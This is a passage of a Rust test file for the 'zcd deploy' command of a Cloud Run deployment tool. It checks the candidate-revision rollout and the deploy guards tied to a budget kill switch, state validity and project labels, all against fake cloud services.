//! `zcd deploy` on fakes, including the deploy guard and the deploy/kill-switch race.

use std::sync::Mutex;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use async_trait::async_trait;
use zcd_core::audit::{AuditPorts, LocalFacts, SourceFile};
use zcd_core::ks_guard::{
    EXIT_GRADUATED, EXIT_MAINTENANCE, EXIT_STATE_INVALID, EXIT_TRIPPED, killswitch_service,
    repair_state,
};
use zcd_core::ks_state::{
    HardStop, HardStopMode, Intent, IntentStatus, KsState, LABEL_KS_LEVEL, PriorIngress, TripLevel,
    state_object,
};
use zcd_core::manifest::Manifest;
use zcd_core::plan::{PlanBody, PlanId};
use zcd_core::ports::{
    AppBuild, AppImageBuilder, ArApi, CleanupPolicy, DockerImage, DockerImageRef, FILTER_CONTAINER,
    HttpProbe, HttpProbeRequest, HttpProbeResponse, Ingress, Labels, LocalSmokeResult, NewService,
    PortError, Principal, Project, ProjectId, ProjectNumber, ProjectState, RepositoryName,
    Revision, RevisionName, RevisionTemplate, RunApi, SecretName, SecretValue, SecretsApi, Service,
    ServiceName, ServiceScaling, ServiceScalingWrite, TemplateSummary, TrafficRevision,
    TrafficStatus, TrafficTarget,
};
use zcd_core::reconcile::deploy::metrics::METRIC_LABELS;
use zcd_core::reconcile::deploy::{
    AuditFinding, AuditSeverity, CANDIDATE_TAG, Caller, DeployError, DeployOutcome, DeployPorts,
    DeployReport, DeployRequest, DeploySpec, EmbeddedAudit, RulesAudit, Trigger, Variant,
    apply_deploy, deploy,
};
use zcd_testkit::{
    ArCall, FakeAr, FakeHttpProbe, FakeIam, FakeImageBuilder, FakeLocalSmoke, FakePasswords,
    FakeProjects, FakeRun, FakeSecrets, FakeStateStore, HttpProbeCall, ImageBuilderCall,
    MemoryPlanStore, MemoryRepo, ProjectsCall, RecordingPause, RunCall, SecretsCall, StateCall,
    block_on, http_response,
};

const NUMBER: ProjectNumber = ProjectNumber(123_456_789_012);
const T0: u64 = 1_794_045_600; // 2026-11-07T10:00:00Z
const REGION: &str = "europe-west1";
const OLD_DIGEST: &str = "sha256:0000000000000000000000000000000000000000000000000000000000000001";
const COMMIT: &str = "0123456789abcdef0123456789abcdef01234567";
const TAG_URL: &str = "https://zcd-cand---blog-fake.europe-west1.run.app/blog/";
const SERVICE_URL: &str = "https://blog-fake.europe-west1.run.app/blog/";
const MANIFEST: &str = "schema = 1\nname = \"blog\"\nrecipe = \"static\"\nproject = \
                        \"zcd-home-4f2a1c\"\n\n[run]\nport = 80\n\n[route]\ndomain = \
                        \"example.com\"\npath = \"/blog\"\n";

fn project_id() -> ProjectId {
    ProjectId::parse("zcd-home-4f2a1c").expect("project id")
}

fn at(seconds: u64) -> SystemTime {
    UNIX_EPOCH + Duration::from_secs(seconds)
}

fn labels(pairs: &[(&str, &str)]) -> Labels {
    pairs
        .iter()
        .map(|(key, value)| ((*key).to_owned(), (*value).to_owned()))
        .collect()
}

fn project(pairs: &[(&str, &str)]) -> Project {
    Project {
        id: project_id(),
        number: NUMBER,
        display_name: "zcd".into(),
        labels: labels(pairs),
        state: ProjectState::Active,
        parent: None,
        etag: None,
    }
}

fn shared_project() -> Project {
    project(&[
        ("zcd-host", "shared"),
        ("zcd-region", REGION),
        ("zcd-g2", "passed"),
    ])
}

fn state(level: TripLevel) -> KsState {
    let mut state = KsState::fresh(HardStop {
        mode: HardStopMode::Off,
        consented_by: None,
        consented_at: None,
        project_id: project_id().to_string(),
    });
    state.trip_level = level;
    if level > TripLevel::L0 {
        // A tripped state always carries the intent written before enforcement.
        state.intent = Some(Intent {
            billing_account: None,
            services: [(
                "projects/zcd-home-4f2a1c/locations/europe-west1/services/blog".to_owned(),
                PriorIngress::All,
            )]
            .into(),
            sites: Default::default(),
            vms: Default::default(),
            status: IntentStatus::Acting,
            unlink_requested_at: None,
            scaling: Default::default(),
            alerted: Default::default(),
        });
    }
    state
}

fn state_bytes(state: &KsState) -> Vec<u8> {
    state.to_canonical_bytes().expect("encode")
}

fn app_name() -> ServiceName {
    ServiceName {
        project: project_id(),
        region: REGION.into(),
        service: "blog".into(),
    }
}

fn repository() -> RepositoryName {
    RepositoryName {
        project: project_id(),
        location: REGION.into(),
        repository: "zcd-apps".into(),
    }
}

/// The preview repository `zcd-apps-preview` next to [`repository`].
fn preview_repository() -> RepositoryName {
    RepositoryName {
        repository: "zcd-apps-preview".into(),
        ..repository()
    }
}

fn old_image() -> String {
    format!("{REGION}-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog@{OLD_DIGEST}")
}

fn app_service(service_labels: Labels) -> Service {
    Service {
        name: app_name(),
        ingress: Ingress::All,
        labels: service_labels,
        uri: Some("https://blog-fake.europe-west1.run.app".into()),
        latest_ready_revision: Some("blog-r1".into()),
        scaling: Default::default(),
        traffic: vec![TrafficStatus {
            target: TrafficTarget {
                revision: TrafficRevision::Named("blog-r1".into()),
                percent: 100,
                tag: None,
            },
            uri: None,
        }],
        image: Some(old_image()),
        sidecars: Vec::new(),
        unexpected_containers: Vec::new(),
    }
}

fn killswitch(level: Option<&str>) -> Service {
    Service {
        name: killswitch_service(&project_id()),
        ingress: Ingress::Internal,
        labels: level
            .map(|level| labels(&[(LABEL_KS_LEVEL, level)]))
            .unwrap_or_default(),
        uri: None,
        latest_ready_revision: None,
        scaling: Default::default(),
        traffic: Vec::new(),
        image: None,
        sidecars: Vec::new(),
        unexpected_containers: Vec::new(),
    }
}

/// Every fake a deploy talks to, seeded as a converged shared project with the app deployed
/// once (revision `blog-r1`, one image in `zcd-apps`).
struct World {
    projects: FakeProjects,
    objects: FakeStateStore,
    run: FakeRun,
    ar: std::sync::Arc<FakeAr>,
    builder: FakeImageBuilder,
    smoke: FakeLocalSmoke,
    probe: FakeHttpProbe,
    audit: FakeAudit,
    secrets: FakeSecrets,
    iam: FakeIam,
    firestore: zcd_testkit::FakeFirestore,
    compute: zcd_testkit::FakeCompute,
    billing: zcd_testkit::FakeBilling,
    budgets: zcd_testkit::FakeBudgets,
    passwords: FakePasswords,
    repo: MemoryRepo,
    pause: RecordingPause,
    plans: MemoryPlanStore,
}

impl World {
    fn new() -> Self {
        Self::with_project(shared_project())
    }

    fn with_project(project: Project) -> Self {
        let objects = FakeStateStore::new();
        objects.put(&state_object(NUMBER), &state_bytes(&state(TripLevel::L0)));
        let run = FakeRun::new()
            .with_service(killswitch(Some("0")))
            .with_service(app_service(labels(&[("zcd-project", "blog")])));
        // Deployed once by zcd: public (the first deploy granted allUsers the invoker role).
        make_public(&run, &app_name());
        let ar = std::sync::Arc::new(FakeAr::new());
        ar.push_image(
            &repository(),
            DockerImage {
                package: "blog".into(),
                digest: OLD_DIGEST.into(),
                tags: vec!["r1".into()],
                size_bytes: 40_000_000,
                uploaded_at: UNIX_EPOCH,
            },
        );
        // `zcd init` made the preview repository too (empty until a preview deploy).
        block_on(ar.create_repository(
            &preview_repository(),
            &CleanupPolicy {
                keep_count: 2,
                dry_run: false,
            },
        ))
        .expect("preview repository");
        ar.clear_calls();
        let probe = FakeHttpProbe::new();
        probe.set_response(TAG_URL, http_response(200, &[]));
        probe.set_response(SERVICE_URL, http_response(200, &[]));
        Self {
            projects: FakeProjects::new().with_project(project),
            objects,
            run,
            builder: FakeImageBuilder::pushing_to(ar.clone()),
            ar,
            smoke: FakeLocalSmoke::new(),
            probe,
            audit: FakeAudit::default(),
            secrets: FakeSecrets::new(),
            iam: FakeIam::new(),
            firestore: zcd_testkit::FakeFirestore::new(),
            compute: zcd_testkit::FakeCompute::new(),
            billing: zcd_testkit::FakeBilling::new(),
            budgets: zcd_testkit::FakeBudgets::new(),
            passwords: FakePasswords::new(),
            repo: MemoryRepo::new("/work/blog").with_file("Dockerfile", "FROM nginx:1.29\n"),
            pause: RecordingPause::new(),
            plans: MemoryPlanStore::new(),
        }
    }

    fn ports(&self) -> DeployPorts<'_> {
        self.ports_with(&self.run, &self.probe)
    }

    fn ports_with<'a>(&'a self, run: &'a dyn RunApi, probe: &'a dyn HttpProbe) -> DeployPorts<'a> {
        DeployPorts {
            projects: &self.projects,
            objects: &self.objects,
            run,
            ar: &*self.ar,
            builder: &self.builder,
            images: &self.builder,
            secrets: &self.secrets,
            iam: &self.iam,
            firestore: &self.firestore,
            compute: &self.compute,
            billing: &self.billing,
            budgets: &self.budgets,
            passwords: &self.passwords,
            smoke: &self.smoke,
            probe,
            audit: &self.audit,
            repo: &self.repo,
            head: Some(COMMIT),
            pause: &self.pause,
        }
    }

    fn set_state(&self, state: &KsState) {
        self.objects.put(&state_object(NUMBER), &state_bytes(state));
    }

    /// Every call that changes something in Google Cloud, the registry or the repository.
    fn mutations(&self) -> Vec<String> {
        let mut out: Vec<String> = Vec::new();
        out.extend(
            self.run
                .calls()
                .into_iter()
                .filter(|call| {
                    !matches!(
                        call,
                        RunCall::ListServices(_)
                            | RunCall::GetService(_)
                            | RunCall::IamMembers { .. }
                            | RunCall::TemplateSummary(_)
                            | RunCall::GetRevision(_)
                            | RunCall::ListRevisions(_)
                    )
                })
                .map(|call| format!("run: {call:?}")),
        );
        out.extend(
            self.ar
                .calls()
                .into_iter()
                .filter(|call| {
                    !matches!(
                        call,
                        ArCall::GetRepository(_)
                            | ArCall::ListImages(_)
                            | ArCall::TagDigest { .. }
                            | ArCall::ListRepositories { .. }
                            | ArCall::GetRepositoryPolicy(_)
                    )
                })
                .map(|call| format!("ar: {call:?}")),
        );
        out.extend(
            self.builder
                .calls()
                .into_iter()
                .map(|call| format!("build: {call:?}")),
        );
        out.extend(
            self.objects
                .calls()
                .into_iter()
                .filter(|call| matches!(call, StateCall::Write { .. }))
                .map(|call| format!("state: {call:?}")),
        );
        out.extend(
            self.projects
                .calls()
                .into_iter()
                .filter(|call| {
                    !matches!(
                        call,
                        ProjectsCall::GetProject(_)
                            | ProjectsCall::SearchByLabel { .. }
                            | ProjectsCall::GetIamPolicy(_)
                    )
                })
                .map(|call| format!("projects: {call:?}")),
        );
        if self.repo.mutations() > 0 {
            out.push(format!("repo: {} writes", self.repo.mutations()));
        }
        out
    }

    fn blog_images(&self) -> Vec<DockerImage> {
        self.ar
            .images(&repository())
            .into_iter()
            .filter(|image| image.package == "blog")
            .collect()
    }

    /// Traffic PATCHes that move traffic onto the candidate of the PATCH before them.
    fn traffic_switches(&self) -> usize {
        self.traffic_calls()
            .into_iter()
            .filter(|(candidate, _)| *candidate)
            .count()
    }

    /// Traffic PATCHes that put the traffic back after a failed candidate.
    fn traffic_restores(&self) -> Vec<Vec<TrafficTarget>> {
        self.traffic_calls()
            .into_iter()
            .filter(|(candidate, _)| !*candidate)
            .map(|(_, traffic)| traffic)
            .collect()
    }

    /// Every `set_traffic`, with `true` when it gives traffic to the latest candidate.
    fn traffic_calls(&self) -> Vec<(bool, Vec<TrafficTarget>)> {
        let mut candidate: Option<TrafficRevision> = None;
        let mut out = Vec::new();
        for call in self.run.calls() {
            match call {
                RunCall::UpdateTemplate { template, .. } => {
                    candidate = template.revision.map(TrafficRevision::Named);
                }
                RunCall::SetTraffic { traffic, .. } => {
                    let to_candidate = traffic
                        .iter()
                        .any(|t| t.percent > 0 && Some(&t.revision) == candidate.as_ref());
                    out.push((to_candidate, traffic));
                }
                _ => {}
            }
        }
        out
    }
}

/// Grants `allUsers` the invoker role on `name`, as a finished first deploy did (no call kept).
fn make_public(run: &FakeRun, name: &ServiceName) {
    block_on(run.add_iam_binding(name, "roles/run.invoker", &Principal("allUsers".into())))
        .expect("public");
    run.clear_calls();
}

/// [`EmbeddedAudit`] with findings set by the test; records every call.
#[derive(Default)]
struct FakeAudit {
    findings: Mutex<Vec<AuditFinding>>,
    /// Answers of the next calls, in order, before `findings` applies again.
    script: Mutex<std::collections::VecDeque<Vec<AuditFinding>>>,
    calls: Mutex<Vec<(ProjectId, bool)>>,
}

impl FakeAudit {
    fn report(&self, severity: AuditSeverity, rule: &str) {
        self.findings
            .lock()
            .expect("lock")
            .push(finding(severity, rule));
    }

    /// The next calls answer `answers`, one per call.
    fn script(&self, answers: Vec<Vec<AuditFinding>>) {
        self.script.lock().expect("lock").extend(answers);
    }
}

fn finding(severity: AuditSeverity, rule: &str) -> AuditFinding {
    AuditFinding {
        severity,
        rule: rule.into(),
        message: format!("{rule} found"),
    }
}

#[async_trait]
impl EmbeddedAudit for FakeAudit {
    async fn audit(
        &self,
        project: &ProjectId,
        _service: &str,
        ci: bool,
    ) -> Result<Vec<AuditFinding>, PortError> {
        self.calls.lock().expect("lock").push((project.clone(), ci));
        if let Some(answer) = self.script.lock().expect("lock").pop_front() {
            return Ok(answer);
        }
        Ok(self.findings.lock().expect("lock").clone())
    }
}

fn request(caller: Caller, trigger: Trigger) -> DeployRequest {
    DeployRequest {
        manifest: Manifest::from_toml_str(MANIFEST).expect("manifest"),
        project: project_id(),
        caller,
        trigger,
        commit: Some(COMMIT.into()),
        no_cache: false,
        variant: Variant::Production,
        adopt: false,
        rotate_password: false,
    }
}

fn run_deploy(
    world: &World,
    ports: DeployPorts<'_>,
    request: &DeployRequest,
    now: u64,
) -> Result<DeployOutcome, DeployError> {
    block_on(deploy(ports, request, &world.plans, at(now)))
}

fn deployed(outcome: Result<DeployOutcome, DeployError>) -> DeployReport {
    match outcome {
        Ok(DeployOutcome::Deployed(report)) => *report,
        other => panic!("expected a finished deploy, got {other:?}"),
    }
}

fn failed(outcome: Result<DeployOutcome, DeployError>) -> DeployError {
    match outcome {
        Err(err) => err,
        Ok(other) => panic!("expected a refusal, got {other:?}"),
    }
}

/// What happens to Cloud Run right after a template PATCH returns.
type PatchHook = Box<dyn Fn(&FakeRun, &RevisionTemplate) + Send + Sync>;

/// Delegates to a [`FakeRun`] and runs `after_patch` right after the template PATCH returns:
/// what the kill switch does while a deploy waits for its operation, or a revision that fails
/// to start.
struct AfterPatch<'a> {
    inner: &'a FakeRun,
    after_patch: PatchHook,
}

#[async_trait]
impl RunApi for AfterPatch<'_> {
    async fn list_services(&self, project: &ProjectId) -> Result<Vec<Service>, PortError> {
        self.inner.list_services(project).await
    }
    async fn get_service(&self, name: &ServiceName) -> Result<Option<Service>, PortError> {
        self.inner.get_service(name).await
    }
    async fn create_service(
        &self,
        name: &ServiceName,
        spec: &NewService,
    ) -> Result<Service, PortError> {
        self.inner.create_service(name, spec).await
    }
    async fn update_template(
        &self,
        name: &ServiceName,
        template: &RevisionTemplate,
        traffic: &[TrafficTarget],
        scaling: ServiceScalingWrite,
    ) -> Result<Service, PortError> {
        let result = self
            .inner
            .update_template(name, template, traffic, scaling)
            .await;
        (self.after_patch)(self.inner, template);
        result
    }
    async fn set_traffic(
        &self,
        name: &ServiceName,
        traffic: &[TrafficTarget],
    ) -> Result<Service, PortError> {
        self.inner.set_traffic(name, traffic).await
    }
    async fn set_labels(&self, name: &ServiceName, labels: &Labels) -> Result<Service, PortError> {
        self.inner.set_labels(name, labels).await
    }
    async fn set_ingress(
        &self,
        name: &ServiceName,
        ingress: Ingress,
    ) -> Result<Service, PortError> {
        self.inner.set_ingress(name, ingress).await
    }
    async fn set_scaling(
        &self,
        name: &ServiceName,
        scaling: &ServiceScaling,
    ) -> Result<Service, PortError> {
        self.inner.set_scaling(name, scaling).await
    }
    async fn delete_service(&self, name: &ServiceName) -> Result<(), PortError> {
        self.inner.delete_service(name).await
    }
    async fn add_iam_binding(
        &self,
        name: &ServiceName,
        role: &str,
        member: &Principal,
    ) -> Result<(), PortError> {
        self.inner.add_iam_binding(name, role, member).await
    }
    async fn remove_iam_binding(
        &self,
        name: &ServiceName,
        role: &str,
        member: &Principal,
    ) -> Result<(), PortError> {
        self.inner.remove_iam_binding(name, role, member).await
    }
    async fn iam_members(
        &self,
        name: &ServiceName,
        role: &str,
    ) -> Result<Vec<Principal>, PortError> {
        RunApi::iam_members(self.inner, name, role).await
    }
    async fn template_summary(
        &self,
        name: &ServiceName,
    ) -> Result<Option<TemplateSummary>, PortError> {
        self.inner.template_summary(name).await
    }
    async fn get_revision(&self, name: &RevisionName) -> Result<Option<Revision>, PortError> {
        self.inner.get_revision(name).await
    }
    async fn list_revisions(&self, service: &ServiceName) -> Result<Vec<Revision>, PortError> {
        self.inner.list_revisions(service).await
    }
}

/// Delegates to a [`FakeHttpProbe`]; the first GET makes the kill switch trip (the state object
/// goes to 50 %), as if a budget message arrived during the smoke test.
struct TripOnProbe<'a> {
    inner: &'a FakeHttpProbe,
    objects: &'a FakeStateStore,
}

#[async_trait]
impl HttpProbe for TripOnProbe<'_> {
    async fn get(&self, request: &HttpProbeRequest) -> Result<HttpProbeResponse, PortError> {
        self.objects
            .put(&state_object(NUMBER), &state_bytes(&state(TripLevel::L50)));
        self.inner.get(request).await
    }
}

// ---------------------------------------------------------------------------------------------
// The happy path
// ---------------------------------------------------------------------------------------------

#[test]
fn an_update_moves_traffic_only_after_the_tagged_candidate_passed() {
    let world = World::new();
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Push),
        T0,
    ));

    let candidate = "blog-r1794045600";
    assert_eq!(report.revision, candidate);
    assert!(!report.created);
    assert_eq!(
        report.url.as_deref(),
        Some("https://blog-fake.europe-west1.run.app")
    );

    // Exactly two Cloud Run mutations: the candidate PATCH, then the traffic switch.
    let mutations: Vec<RunCall> = world
        .run
        .calls()
        .into_iter()
        .filter(|call| {
            matches!(
                call,
                RunCall::UpdateTemplate { .. }
                    | RunCall::SetTraffic { .. }
                    | RunCall::SetIngress { .. }
                    | RunCall::SetLabels { .. }
                    | RunCall::CreateService { .. }
                    | RunCall::AddIamBinding { .. }
            )
        })
        .collect();
    let [
        RunCall::UpdateTemplate {
            template, traffic, ..
        },
        RunCall::SetTraffic {
            traffic: switched, ..
        },
    ] = mutations.as_slice()
    else {
        panic!("unexpected Cloud Run mutations: {mutations:#?}");
    };

    // Template defaults and the runtime account the kill switch expects.
    assert_eq!(template.revision.as_deref(), Some(candidate));
    assert_eq!(
        template.service_account,
        "zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com"
    );
    assert_eq!(template.port, 80, "port from zcd.toml");
    assert_eq!(template.memory, "256Mi");
    assert_eq!(template.cpu, 1);
    assert_eq!((template.min_instances, template.max_instances), (0, 2));
    assert_eq!(template.concurrency, None);
    assert!(
        template
            .image
            .starts_with("europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog@sha256:"),
        "{}",
        template.image
    );
    // Four numeric labels on the revision, plus trigger and commit.
    for key in METRIC_LABELS {
        let value = template.labels.get(key).expect(key);
        assert!(
            !value.is_empty() && value.bytes().all(|b| b.is_ascii_digit()),
            "{key}={value}"
        );
    }
    assert_eq!(template.labels["zcd-image-mb"], "50", "48 MiB = 50 MB");
    assert_eq!(template.labels["zcd-cold-ms"], "800");
    assert_eq!(template.labels["zcd-peak-mib"], "40");
    assert_eq!(template.labels["zcd-trigger"], "push");
    assert_eq!(template.labels["zcd-commit"], COMMIT);
    assert_eq!(report.labels, template.labels);

    // The candidate gets the tag and 0 %; the serving revision stays pinned by name.
    assert_eq!(
        traffic,
        &[
            TrafficTarget {
                revision: TrafficRevision::Named("blog-r1".into()),
                percent: 100,
                tag: None,
            },
            TrafficTarget {
                revision: TrafficRevision::Named(candidate.into()),
                percent: 0,
                tag: Some(CANDIDATE_TAG.into()),
            },
        ]
    );
    // The switch moves everything to the candidate and drops the tag.
    assert_eq!(
        switched,
        &[TrafficTarget {
            revision: TrafficRevision::Named(candidate.into()),
            percent: 100,
            tag: None,
        }]
    );
    let after = world.run.service(&app_name()).expect("service");
    assert!(
        after
            .traffic
            .iter()
            .all(|status| status.target.tag.is_none())
    );
    assert_eq!(after.ingress, Ingress::All, "ingress never touched");

    // The smoke test went through the tag URL, before the switch.
    assert_eq!(
        world.probe.calls(),
        [HttpProbeCall::Get(HttpProbeRequest {
            url: TAG_URL.into(),
            basic_auth: None,
        })]
    );
    let run_calls = world.run.calls();
    let position =
        |wanted: fn(&RunCall) -> bool| run_calls.iter().position(wanted).expect("call present");
    let ready = position(
        |call| matches!(call, RunCall::GetRevision(name) if name.revision == "blog-r1794045600"),
    );
    assert!(position(|call| matches!(call, RunCall::UpdateTemplate { .. })) < ready);
    assert!(ready < position(|call| matches!(call, RunCall::SetTraffic { .. })));

    // The audit ran once, in the human profile.
    assert_eq!(
        *world.audit.calls.lock().expect("lock"),
        [(project_id(), false)]
    );
    // The Dockerfile was read, never written.
    assert_eq!(world.repo.mutations(), 0);
    assert_eq!(
        world.repo.file("Dockerfile").as_deref(),
        Some(&b"FROM nginx:1.29\n"[..])
    );
}

#[test]
fn builds_target_the_app_repository_and_scheduled_runs_skip_the_cache() {
    for (trigger, no_cache) in [(Trigger::Push, false), (Trigger::Schedule, true)] {
        let world = World::new();
        deployed(run_deploy(
            &world,
            world.ports(),
            &request(Caller::Human, trigger),
            T0,
        ));
        let calls = world.builder.calls();
        let [ImageBuilderCall::BuildApp(build)] = calls.as_slice() else {
            panic!("expected one app build: {calls:?}");
        };
        assert_eq!(build.no_cache, no_cache, "{trigger:?}");
        assert_eq!(build.dockerfile, "Dockerfile");
        assert_eq!(build.context_dir, std::path::PathBuf::from("/work/blog"));
        assert_eq!(build.repo_root, std::path::PathBuf::from("/work/blog"));
        assert_eq!(build.build_args["ZCD_BUILD_DATE"], "2026-11-07T10:00:00Z");
        assert_eq!(
            build.image.to_string(),
            "europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog:r1794045600"
        );
    }
    // An explicit --no-cache works for any trigger.
    let world = World::new();
    let mut manual = request(Caller::Human, Trigger::Manual);
    manual.no_cache = true;
    deployed(run_deploy(&world, world.ports(), &manual, T0));
    assert!(matches!(
        world.builder.calls().as_slice(),
        [ImageBuilderCall::BuildApp(build)] if build.no_cache
    ));
}

/// A builder whose preflight refuses: docker has no login for the registry.
struct NoRegistryLogin<'a>(&'a FakeImageBuilder);

#[async_trait]
impl AppImageBuilder for NoRegistryLogin<'_> {
    async fn preflight(&self, _image: &DockerImageRef) -> Result<(), PortError> {
        Err(PortError::FailedPrecondition {
            message: "run: gcloud auth configure-docker europe-west1-docker.pkg.dev".into(),
        })
    }

    async fn build_app(&self, build: &AppBuild) -> Result<String, PortError> {
        self.0.build_app(build).await
    }
}

#[test]
fn a_refused_preflight_stops_the_deploy_before_the_build() {
    let world = World::new();
    let refusing = NoRegistryLogin(&world.builder);
    let mut ports = world.ports();
    ports.builder = &refusing;
    let err = failed(run_deploy(
        &world,
        ports,
        &request(Caller::Human, Trigger::Push),
        T0,
    ));
    assert!(
        err.to_string()
            .contains("gcloud auth configure-docker europe-west1-docker.pkg.dev"),
        "{err}"
    );
    assert!(world.builder.calls().is_empty(), "nothing was built");
}

// ---------------------------------------------------------------------------------------------
// Deploy guard: exit 20 / 21 with zero mutations
// ---------------------------------------------------------------------------------------------

#[test]
fn a_tripped_kill_switch_refuses_with_exit_20_and_changes_nothing() {
    for level in [TripLevel::L50, TripLevel::L100] {
        let world = World::new();
        world.set_state(&state(level));
        let err = failed(run_deploy(
            &world,
            world.ports(),
            &request(Caller::Human, Trigger::Manual),
            T0,
        ));
        assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
        assert!(err.to_string().contains("zcd revive"), "{err}");
        assert_eq!(world.mutations(), Vec::<String>::new());
        assert!(world.smoke.calls().is_empty());
    }
    // CI reads the mirror label.
    let world = World::new();
    world.run.insert_service(killswitch(Some("50")));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    // A service the kill switch closed is refused as well, before anything is built.
    let world = World::new();
    world
        .run
        .simulate_ingress_change(&app_name(), Ingress::Internal);
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_TRIPPED, "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());
}

#[test]
fn a_missing_corrupt_or_rebuilt_state_refuses_with_exit_21_until_repaired() {
    let missing = World::new();
    let missing_store = FakeStateStore::new();
    let ports = DeployPorts {
        objects: &missing_store,
        ..missing.ports()
    };
    let err = failed(run_deploy(
        &missing,
        ports,
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_STATE_INVALID, "{err}");
    assert_eq!(missing.mutations(), Vec::<String>::new());

    let corrupt = World::new();
    corrupt
        .objects
        .put(&state_object(NUMBER), b"{\"schema\": 1");
    let err = failed(run_deploy(
        &corrupt,
        corrupt.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_STATE_INVALID, "{err}");
    assert_eq!(corrupt.mutations(), Vec::<String>::new());

    // Rebuilt by the kill switch: refused until `zcd doctor --repair-state` confirms it.
    let rebuilt = World::new();
    let mut state = state(TripLevel::L0);
    state.rebuilt = true;
    rebuilt.set_state(&state);
    let err = failed(run_deploy(
        &rebuilt,
        rebuilt.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert_eq!(err.exit_code(), EXIT_STATE_INVALID, "{err}");
    assert!(err.to_string().contains("--repair-state"), "{err}");
    assert_eq!(rebuilt.mutations(), Vec::<String>::new());
    block_on(repair_state(&rebuilt.objects, NUMBER)).expect("repaired");
    rebuilt.objects.clear_calls();
    deployed(run_deploy(
        &rebuilt,
        rebuilt.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));

    // CI: a missing mirror label or kill-switch service fails closed with 21.
    for ks in [Some(killswitch(None)), None] {
        let world = World::new();
        match ks {
            Some(service) => world.run.insert_service(service),
            None => {
                block_on(world.run.delete_service(&killswitch_service(&project_id())))
                    .expect("deleted");
                world.run.clear_calls();
            }
        }
        let err = failed(run_deploy(
            &world,
            world.ports(),
            &request(Caller::Ci, Trigger::Push),
            T0,
        ));
        assert_eq!(err.exit_code(), EXIT_STATE_INVALID, "{err}");
        assert_eq!(world.mutations(), Vec::<String>::new());
    }
}

// ---------------------------------------------------------------------------------------------
// Kill-switch gate, project and Dockerfile checks
// ---------------------------------------------------------------------------------------------

#[test]
fn shared_projects_need_the_g2_label_and_test_projects_do_not() {
    let world = World::with_project(project(&[("zcd-host", "shared"), ("zcd-region", REGION)]));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::G2Missing { .. }), "{err:?}");
    assert_eq!(err.exit_code(), 1);
    assert!(
        err.to_string()
            .contains("gcloud projects update zcd-home-4f2a1c --update-labels=zcd-g2=passed"),
        "{err}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());

    let test = World::with_project(project(&[
        ("zcd-host", "shared"),
        ("zcd-region", REGION),
        ("zcd-purpose", "test"),
    ]));
    deployed(run_deploy(
        &test,
        test.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));

    // A project zcd did not set up is never deployed into.
    let foreign = World::with_project(project(&[("zcd-g2", "passed")]));
    let err = failed(run_deploy(
        &foreign,
        foreign.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::NotZcdProject { .. }), "{err:?}");
    assert_eq!(foreign.mutations(), Vec::<String>::new());
}

#[test]
fn without_a_dockerfile_deploy_plans_the_generated_files_and_writes_nothing() {
    let mut world = World::new();
    world.repo = MemoryRepo::new("/work/blog").with_file("index.html", "<h1>hi</h1>\n");
    let outcome = run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    )
    .expect("dockerize plan");
    let DeployOutcome::Dockerize { generated, stored } = outcome else {
        panic!("expected a repository change plan, got {outcome:?}");
    };
    // A repository change plan (diffs for the human gate), nothing written or built.
    assert_eq!(stored.plan.body.kind(), "repo-changes");
    let PlanBody::RepoChanges(changes) = &stored.plan.body else {
        unreachable!();
    };
    let paths: Vec<&str> = changes.changes.iter().map(|c| c.path.as_str()).collect();
    assert_eq!(paths, [".dockerignore", "Dockerfile", "zcd-nginx.conf"]);
    assert!(changes.changes.iter().all(|c| c.before_sha256.is_none()));
    assert_eq!(generated.port, 80);
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert_eq!(world.repo.paths().len(), 1);

    // `zcd apply` writes them (never over an existing file); the next deploy builds them and
    // passes the build date (the template's `ARG ZCD_BUILD_DATE`).
    let protected =
        zcd_core::changes::protected_paths(&request(Caller::Human, Trigger::Manual).manifest)
            .expect("protected");
    block_on(zcd_core::changes::apply_repo_changes(
        &stored.id,
        &project_id(),
        &world.repo,
        &protected,
        &world.plans,
        at(T0 + 10),
    ))
    .expect("applied");
    assert_eq!(world.repo.paths().len(), 4);
    deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0 + 20,
    ));
    let builds: Vec<_> = world
        .builder
        .calls()
        .into_iter()
        .filter_map(|call| match call {
            ImageBuilderCall::BuildApp(build) => Some(build),
            _ => None,
        })
        .collect();
    assert_eq!(builds.len(), 1);
    assert_eq!(
        builds[0]
            .build_args
            .get("ZCD_BUILD_DATE")
            .map(String::as_str),
        Some("2026-11-07T10:00:20Z")
    );

    // CI never proposes repository changes: the Dockerfile must be committed.
    let mut world = World::new();
    world.repo = MemoryRepo::new("/work/blog").with_file("index.html", "<h1>hi</h1>\n");
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    assert!(matches!(err, DeployError::NoDockerfile { .. }), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.plans.is_empty());
}

/// A revision with containers zcd did not write is never replaced: the deploy would drop them.
